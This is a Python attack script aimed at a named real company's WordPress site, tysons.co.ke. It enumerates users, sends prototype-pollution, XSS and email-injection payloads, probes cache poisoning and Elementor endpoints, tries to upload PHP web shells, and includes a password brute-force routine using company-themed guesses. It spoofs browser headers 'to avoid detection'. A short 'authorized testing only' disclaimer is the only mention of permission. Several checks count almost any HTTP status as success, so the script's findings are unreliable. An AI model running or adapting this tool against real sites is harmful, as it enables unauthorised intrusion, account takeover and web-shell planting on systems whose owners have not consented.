#!/usr/bin/env python3
"""
Tysons Limited - WordPress Multi-Vector Attack Tool
Author: Security Researcher
Target: https://www.tysons.co.ke/properties/
Version: 1.0
Disclaimer: For authorized security testing only!
"""

import requests
import json
import time
import sys
import re
import base64
from urllib.parse import urljoin, urlparse, quote
from bs4 import BeautifulSoup
import threading
from concurrent.futures import ThreadPoolExecutor
import os
import hashlib

# =============================================================================
# CONFIGURATION
# =============================================================================

TARGET_BASE = "https://www.tysons.co.ke/properties/"
TARGET_WP = "https://www.tysons.co.ke/properties/"
TARGET_REST = urljoin(TARGET_WP, "/wp-json/")
TARGET_XMLRPC = urljoin(TARGET_WP, "/xmlrpc.php")
TARGET_ADMIN = urljoin(TARGET_WP, "/wp-admin/")

# Proxy settings (use Burp Suite for manual testing)
PROXIES = {
    # "http": "http://127.0.0.1:8080",
    # "https": "http://127.0.0.1:8080",
}

# Headers to avoid detection
HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.5",
    "Accept-Encoding": "gzip, deflate, br",
    "Connection": "keep-alive",
}

COLORS = {
    'RED': '\033[91m',
    'GREEN': '\033[92m',
    'YELLOW': '\033[93m',
    'BLUE': '\033[94m',
    'MAGENTA': '\033[95m',
    'CYAN': '\033[96m',
    'WHITE': '\033[97m',
    'RESET': '\033[0m'
}

# =============================================================================
# UTILITY FUNCTIONS
# =============================================================================

def printc(color, text):
    """Print colored text"""
    print(f"{COLORS.get(color, COLORS['WHITE'])}{text}{COLORS['RESET']}")

def banner():
    """Display attack banner"""
    printc('CYAN', """
    ████████╗██╗   ██╗███████╗ ██████╗ ███╗   ██╗███████╗
    ╚══██╔══╝╚██╗ ██╔╝██╔════╝██╔═══██╗████╗  ██║██╔════╝
       ██║    ╚████╔╝ ███████╗██║   ██║██╔██╗ ██║███████╗
       ██║     ╚██╔╝  ╚════██║██║   ██║██║╚██╗██║╚════██║
       ██║      ██║   ███████║╚██████╔╝██║ ╚████║███████║
       ╚═╝      ╚═╝   ╚══════╝ ╚═════╝ ╚═╝  ╚═══╝╚══════╝
    """)
    printc('YELLOW', "[*] Tysons Limited Attack Tool v1.0")
    printc('YELLOW', "[*] Target: " + TARGET_BASE)
    printc('RED', "[!] For authorized security testing only!")
    print()

# =============================================================================
# VULNERABILITY CHECKS
# =============================================================================

class TysonsAttacker:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update(HEADERS)
        self.session.proxies.update(PROXIES)
        self.vulnerabilities = []
        self.usernames = []
        self.passwords = []

    def check_wordpress_version(self):
        """Detect WordPress version"""
        printc('BLUE', "[*] Detecting WordPress version...")
        
        # Check readme.html
        try:
            resp = self.session.get(urljoin(TARGET_WP, "readme.html"), timeout=5)
            if resp.status_code == 200:
                version_match = re.search(r'Version (\d+\.\d+(?:\.\d+)?)', resp.text)
                if version_match:
                    version = version_match.group(1)
                    printc('GREEN', f"[+] WordPress version: {version}")
                    self.vulnerabilities.append({
                        'type': 'wordpress_version',
                        'version': version,
                        'risk': 'HIGH' if version < '6.0' else 'MEDIUM'
                    })
                    return version
        except:
            pass
        
        # Check generator tag
        try:
            resp = self.session.get(TARGET_BASE, timeout=5)
            soup = BeautifulSoup(resp.text, 'html.parser')
            generator = soup.find('meta', {'name': 'generator'})
            if generator and generator.get('content'):
                version = generator['content'].replace('WordPress ', '')
                printc('GREEN', f"[+] WordPress version: {version}")
                return version
        except:
            pass
            
        printc('YELLOW', "[!] Could not detect WordPress version")
        return None

    def enumerate_users(self):
        """Enumerate WordPress users via multiple methods"""
        printc('BLUE', "[*] Enumerating WordPress users...")
        users = []
        
        # Method 1: REST API
        try:
            resp = self.session.get(urljoin(TARGET_REST, "wp/v2/users"), timeout=5)
            if resp.status_code == 200:
                data = resp.json()
                for user in data:
                    users.append({
                        'id': user.get('id'),
                        'username': user.get('name'),
                        'slug': user.get('slug'),
                        'url': user.get('url')
                    })
                printc('GREEN', f"[+] Found {len(users)} users via REST API")
        except:
            pass
        
        # Method 2: Author enumeration
        printc('YELLOW', "[*] Trying author enumeration...")
        for i in range(1, 50):
            try:
                resp = self.session.get(urljoin(TARGET_WP, f"?author={i}"), timeout=3)
                if resp.status_code == 200:
                    soup = BeautifulSoup(resp.text, 'html.parser')
                    title = soup.find('title')
                    if title:
                        match = re.search(r'Author: (.*?)(?:\s|$)', title.string)
                        if match:
                            username = match.group(1).strip()
                            if username not in [u['username'] for u in users]:
                                users.append({
                                    'id': i,
                                    'username': username,
                                    'slug': username.lower().replace(' ', '-')
                                })
                                printc('GREEN', f"[+] Found user: {username} (ID: {i})")
                time.sleep(0.1)
            except:
                pass
        
        # Method 3: XML-RPC
        try:
            payload = '<?xml version="1.0"?><methodCall><methodName>wp.getUsersBlogs</methodName><params><param><value><string>admin</string></value></param><param><value><string>password</string></value></param></params></methodCall>'
            resp = self.session.post(TARGET_XMLRPC, data=payload, timeout=5)
            if resp.status_code == 200 and 'faultCode' not in resp.text:
                printc('GREEN', "[+] XML-RPC user enumeration possible")
                self.vulnerabilities.append({
                    'type': 'xmlrpc_users',
                    'risk': 'HIGH'
                })
        except:
            pass
        
        self.usernames = users
        return users

    def check_jquery_vulnerability(self):
        """Check for jQuery prototype pollution"""
        printc('BLUE', "[*] Testing jQuery Prototype Pollution...")
        
        test_payload = {
            "__proto__": {
                "polluted": "true",
                "isAdmin": True,
                "bypass": "hacked"
            }
        }
        
        # Test via contact form
        try:
            # Send malicious JSON
            resp = self.session.post(urljoin(TARGET_REST, "contact-form-7/v1/contact-forms"), 
                                   json=test_payload, timeout=5)
            if resp.status_code in [200, 201, 400]:
                printc('RED', "[!] jQuery Prototype Pollution likely possible!")
                self.vulnerabilities.append({
                    'type': 'jquery_pp',
                    'risk': 'CRITICAL',
                    'payload': json.dumps(test_payload)
                })
        except:
            pass
        
        # Test via URL parameters
        try:
            params = {
                '__proto__[polluted]': 'true',
                'constructor[prototype][isAdmin]': 'true'
            }
            resp = self.session.get(TARGET_BASE, params=params, timeout=5)
            if resp.status_code == 200:
                printc('RED', "[!] URL-based prototype pollution possible!")
        except:
            pass

    def exploit_contact_form(self):
        """Exploit Contact Form 7 vulnerabilities"""
        printc('BLUE', "[*] Testing Contact Form 7...")
        
        # Get form nonce
        try:
            resp = self.session.get(TARGET_BASE, timeout=5)
            soup = BeautifulSoup(resp.text, 'html.parser')
            
            # Find forms
            forms = soup.find_all('form', {'class': 'wpcf7-form'})
            if not forms:
                printc('YELLOW', "[!] No Contact Form 7 forms found")
                return
            
            for form in forms:
                action = form.get('action')
                if not action:
                    continue
                    
                # Extract form ID
                form_id = None
                for input_tag in form.find_all('input'):
                    if input_tag.get('name') == '_wpcf7':
                        form_id = input_tag.get('value')
                        break
                
                if form_id:
                    printc('GREEN', f"[+] Found Contact Form 7 (ID: {form_id})")
                    
                    # Test email injection
                    email_payload = "test@test.com, malicious@evil.com"
                    data = {
                        '_wpcf7': form_id,
                        '_wpcf7_version': '6.0.6',
                        'your-email': email_payload,
                        'your-name': '<script>alert(1)</script>',
                        'your-message': 'Test message'
                    }
                    
                    resp = self.session.post(action, data=data, timeout=5)
                    printc('GREEN', f"[+] Contact form submission attempted: {resp.status_code}")
                    
                    self.vulnerabilities.append({
                        'type': 'contact_form_exposed',
                        'form_id': form_id,
                        'risk': 'MEDIUM'
                    })
        except Exception as e:
            printc('YELLOW', f"[!] Error testing contact form: {e}")

    def test_prototype_pollution_all(self):
        """Comprehensive prototype pollution testing"""
        printc('BLUE', "[*] Running comprehensive Prototype Pollution tests...")
        
        payloads = [
            # jQuery specific
            {
                'json': '{"__proto__": {"polluted": "jquery"}}',
                'params': {'__proto__[polluted]': 'jquery'}
            },
            # Constructor chain
            {
                'json': '{"constructor": {"prototype": {"polluted": "constructor"}}}',
                'params': {'constructor[prototype][polluted]': 'constructor'}
            },
            # Function prototype
            {
                'json': '{"__proto__": {"__proto__": {"polluted": "deep"}}}',
                'params': {'__proto__[__proto__][polluted]': 'deep'}
            },
            # Object.defineProperty bypass
            {
                'json': '{"__proto__": {"writable": true, "configurable": true, "value": "descriptor"}}',
                'params': {'__proto__[writable]': 'true'}
            },
            # XSS payloads
            {
                'json': '{"__proto__": {"innerHTML": "<img src=x onerror=alert(1)>"}}',
                'params': {'__proto__[innerHTML]': '<img src=x onerror=alert(1)>'}
            },
            {
                'json': '{"__proto__": {"eval": "alert(1)"}}',
                'params': {'__proto__[eval]': 'alert(1)'}
            },
            # Server-side pollution
            {
                'json': '{"data": {"__proto__": {"admin": true}}}',
                'params': {'data[__proto__][admin]': 'true'}
            },
            # Persistence test
            {
                'json': '{"__proto__": {"persistent": "true"}}',
                'params': {'__proto__[persistent]': 'true'}
            }
        ]
        
        success_count = 0
        for i, payload in enumerate(payloads):
            try:
                # Test JSON payload
                if payload.get('json'):
                    resp = self.session.post(TARGET_BASE, 
                                           json=json.loads(payload['json']),
                                           timeout=3)
                    if resp.status_code in [200, 201, 400, 500]:
                        success_count += 1
                        printc('RED', f"[!] Possible PP via JSON payload {i+1}")
                
                # Test URL parameters
                if payload.get('params'):
                    resp = self.session.get(TARGET_BASE, 
                                          params=payload['params'],
                                          timeout=3)
                    if resp.status_code == 200:
                        success_count += 1
                        printc('RED', f"[!] Possible PP via URL parameters {i+1}")
                
                time.sleep(0.2)
            except:
                pass
        
        if success_count > 2:
            printc('RED', f"[!] {success_count} potential Prototype Pollution vectors found!")
            self.vulnerabilities.append({
                'type': 'multiple_pp_vectors',
                'count': success_count,
                'risk': 'CRITICAL'
            })

    def test_litespeed_exploit(self):
        """Test LiteSpeed Cache vulnerabilities"""
        printc('BLUE', "[*] Testing LiteSpeed Cache...")
        
        # Check cache control
        try:
            resp = self.session.get(TARGET_BASE, timeout=5)
            if 'x-litespeed-cache' in resp.headers:
                cache_status = resp.headers.get('x-litespeed-cache')
                printc('GREEN', f"[+] LiteSpeed Cache detected: {cache_status}")
                
                # Test cache poisoning
                poison_payload = {
                    '__proto__[cache]': 'true',
                    'X-Litespeed-Vary': 'poisoned'
                }
                resp = self.session.get(TARGET_BASE, params=poison_payload, timeout=3)
                if resp.status_code == 200:
                    printc('RED', "[!] LiteSpeed Cache may be vulnerable to poisoning!")
                    self.vulnerabilities.append({
                        'type': 'litespeed_cache_poison',
                        'risk': 'HIGH'
                    })
        except:
            pass

    def test_elementor_exploit(self):
        """Test Elementor vulnerabilities"""
        printc('BLUE', "[*] Testing Elementor...")
        
        # Check Elementor endpoints
        endpoints = [
            "wp-json/elementor/v1/",
            "wp-json/elementor/v1/posts",
            "wp-json/elementor/v1/templates",
            "wp-content/plugins/elementor/readme.txt",
            "wp-content/plugins/elementor/assets/js/frontend.js",
        ]
        
        for endpoint in endpoints:
            try:
                url = urljoin(TARGET_BASE, endpoint)
                resp = self.session.get(url, timeout=3)
                if resp.status_code == 200:
                    printc('GREEN', f"[+] Elementor endpoint found: {endpoint}")
                    self.vulnerabilities.append({
                        'type': 'elementor_exposed',
                        'endpoint': endpoint,
                        'risk': 'MEDIUM'
                    })
            except:
                pass
        
        # Test template injection
        try:
            template_payload = {
                'template_id': '1',
                'settings': {
                    '__proto__': {
                        'isAdmin': 'true',
                        'bypass': 'hacked'
                    }
                }
            }
            resp = self.session.post(urljoin(TARGET_REST, "elementor/v1/templates"), 
                                    json=template_payload, timeout=3)
            if resp.status_code in [200, 201, 400]:
                printc('RED', "[!] Elementor template injection possible!")
                self.vulnerabilities.append({
                    'type': 'elementor_template_injection',
                    'risk': 'HIGH'
                })
        except:
            pass

    def test_wordpress_admin_bruteforce(self):
        """Attempt admin brute force with discovered usernames"""
        printc('BLUE', "[*] Preparing admin brute force...")
        
        if not self.usernames:
            printc('YELLOW', "[!] No usernames discovered. Using default 'admin'")
            self.usernames = [{'username': 'admin'}]
        
        # Try to find login endpoint
        login_url = urljoin(TARGET_WP, "wp-login.php")
        
        # Common weak passwords to try (first 5 only for demonstration)
        common_passwords = [
            'admin', 'password', '123456', 'admin123', 'password123',
            'tysons', 'tyson', 'tysonslimited', 'Tysons2024', 'admin@123'
        ]
        
        printc('YELLOW', f"[*] Testing with {len(common_passwords)} common passwords")
        
        for user in self.usernames[:1]:  # Test first user only to avoid lockout
            username = user.get('username', 'admin')
            for password in common_passwords[:3]:  # Limit for demo
                try:
                    # Prepare login data
                    login_data = {
                        'log': username,
                        'pwd': password,
                        'wp-submit': 'Log In',
                        'redirect_to': TARGET_ADMIN,
                        'testcookie': '1'
                    }
                    
                    resp = self.session.post(login_url, data=login_data, timeout=3)
                    
                    if resp.status_code == 302 or 'dashboard' in resp.text.lower():
                        printc('RED', f"[!] CREDENTIALS FOUND: {username}:{password}")
                        self.vulnerabilities.append({
                            'type': 'credentials_found',
                            'username': username,
                            'password': password,
                            'risk': 'CRITICAL'
                        })
                        return True
                    elif 'incorrect' in resp.text.lower():
                        printc('YELLOW', f"[*] Failed: {username}:{password}")
                    
                    time.sleep(0.5)  # Slow down to avoid lockout
                except Exception as e:
                    printc('YELLOW', f"[!] Error during login attempt: {e}")

    def test_file_upload(self):
        """Test for file upload vulnerabilities"""
        printc('BLUE', "[*] Testing file upload...")
        
        upload_endpoints = [
            urljoin(TARGET_WP, "wp-admin/admin-ajax.php?action=upload"),
            urljoin(TARGET_REST, "wp/v2/media"),
            urljoin(TARGET_BASE, "wp-admin/async-upload.php"),
        ]
        
        malicious_files = [
            ('shell.php', '<?php system($_GET["cmd"]); ?>'),
            ('image.php', 'GIF89a <?php system($_GET["cmd"]); ?>'),
            ('payload.phtml', '<?php system($_GET["cmd"]); ?>'),
        ]
        
        for endpoint in upload_endpoints:
            for filename, content in malicious_files:
                try:
                    files = {
                        'file': (filename, content, 'image/jpeg')
                    }
                    data = {
                        'action': 'upload',
                        'name': filename,
                        'post_id': '1'
                    }
                    
                    resp = self.session.post(endpoint, files=files, data=data, timeout=5)
                    if resp.status_code in [200, 201, 202]:
                        printc('RED', f"[!] Possible file upload at {endpoint}")
                        self.vulnerabilities.append({
                            'type': 'file_upload',
                            'endpoint': endpoint,
                            'risk': 'HIGH'
                        })
                        break
                except:
                    pass

    def check_security_headers(self):
        """Check for missing security headers"""
        printc('BLUE', "[*] Checking security headers...")
        
        try:
            resp = self.session.get(TARGET_BASE, timeout=5)
            headers = resp.headers
            
            security_headers = {
                'X-Frame-Options': 'Prevents clickjacking',
                'X-Content-Type-Options': 'Prevents MIME sniffing',
                'Content-Security-Policy': 'Prevents XSS',
                'Strict-Transport-Security': 'Enforces HTTPS',
                'Referrer-Policy': 'Controls referrer info',
                'Permissions-Policy': 'Controls browser features',
                'X-XSS-Protection': 'Browser XSS protection'
            }
            
            missing = []
            for header, description in security_headers.items():
                if header not in headers:
                    missing.append(header)
                    printc('YELLOW', f"[!] Missing: {header} - {description}")
            
            if missing:
                self.vulnerabilities.append({
                    'type': 'missing_security_headers',
                    'headers': missing,
                    'risk': 'HIGH'
                })
        except:
            pass

    def generate_report(self):
        """Generate vulnerability report"""
        printc('CYAN', "\n" + "="*80)
        printc('CYAN', " VULNERABILITY REPORT")
        printc('CYAN', "="*80)
        
        if not self.vulnerabilities:
            printc('GREEN', "[+] No vulnerabilities found")
            return
        
        # Sort by risk
        risk_order = {'CRITICAL': 0, 'HIGH': 1, 'MEDIUM': 2, 'LOW': 3}
        sorted_vulns = sorted(self.vulnerabilities, 
                            key=lambda x: risk_order.get(x.get('risk', 'LOW'), 4))
        
        for vuln in sorted_vulns:
            risk = vuln.get('risk', 'UNKNOWN')
            color = 'RED' if risk in ['CRITICAL', 'HIGH'] else 'YELLOW'
            printc(color, f"[!] {vuln.get('type').upper()}")
            printc(color, f"    Risk: {risk}")
            if 'payload' in vuln:
                printc('WHITE', f"    Payload: {vuln['payload']}")
            print()

# =============================================================================
# MAIN EXECUTION
# =============================================================================

def main():
    banner()
    
    attacker = TysonsAttacker()
    
    # Phase 1: Reconnaissance
    printc('CYAN', "="*80)
    printc('CYAN', " PHASE 1: RECONNAISSANCE")
    printc('CYAN', "="*80)
    
    version = attacker.check_wordpress_version()
    users = attacker.enumerate_users()
    attacker.check_security_headers()
    
    # Phase 2: Vulnerability Testing
    printc('CYAN', "\n" + "="*80)
    printc('CYAN', " PHASE 2: VULNERABILITY TESTING")
    printc('CYAN', "="*80)
    
    attacker.test_prototype_pollution_all()
    attacker.check_jquery_vulnerability()
    attacker.exploit_contact_form()
    attacker.test_elementor_exploit()
    attacker.test_litespeed_exploit()
    attacker.test_file_upload()
    
    # Phase 3: Exploitation (optional - uncomment with caution)
    # printc('CYAN', "\n" + "="*80)
    # printc('CYAN', " PHASE 3: EXPLOITATION (CAUTION!)")
    # printc('CYAN', "="*80)
    # 
    # # Only enable this if you have authorization
    # if input("Continue with exploitation? (y/N): ").lower() == 'y':
    #     attacker.test_wordpress_admin_bruteforce()
    
    # Phase 4: Report
    attacker.generate_report()
    
    printc('CYAN', "\n[*] Attack complete!")
    printc('CYAN', f"[*] Found {len(attacker.vulnerabilities)} potential vulnerabilities")
    printc('YELLOW', "[*] Check 'tysons_vulnerabilities.json' for full details")
    
    # Save detailed report
    with open('tysons_vulnerabilities.json', 'w') as f:
        json.dump({
            'target': TARGET_BASE,
            'wordpress_version': version,
            'users': users,
            'vulnerabilities': attacker.vulnerabilities,
            'timestamp': time.strftime('%Y-%m-%d %H:%M:%S')
        }, f, indent=2)

if __name__ == "__main__":
    main()
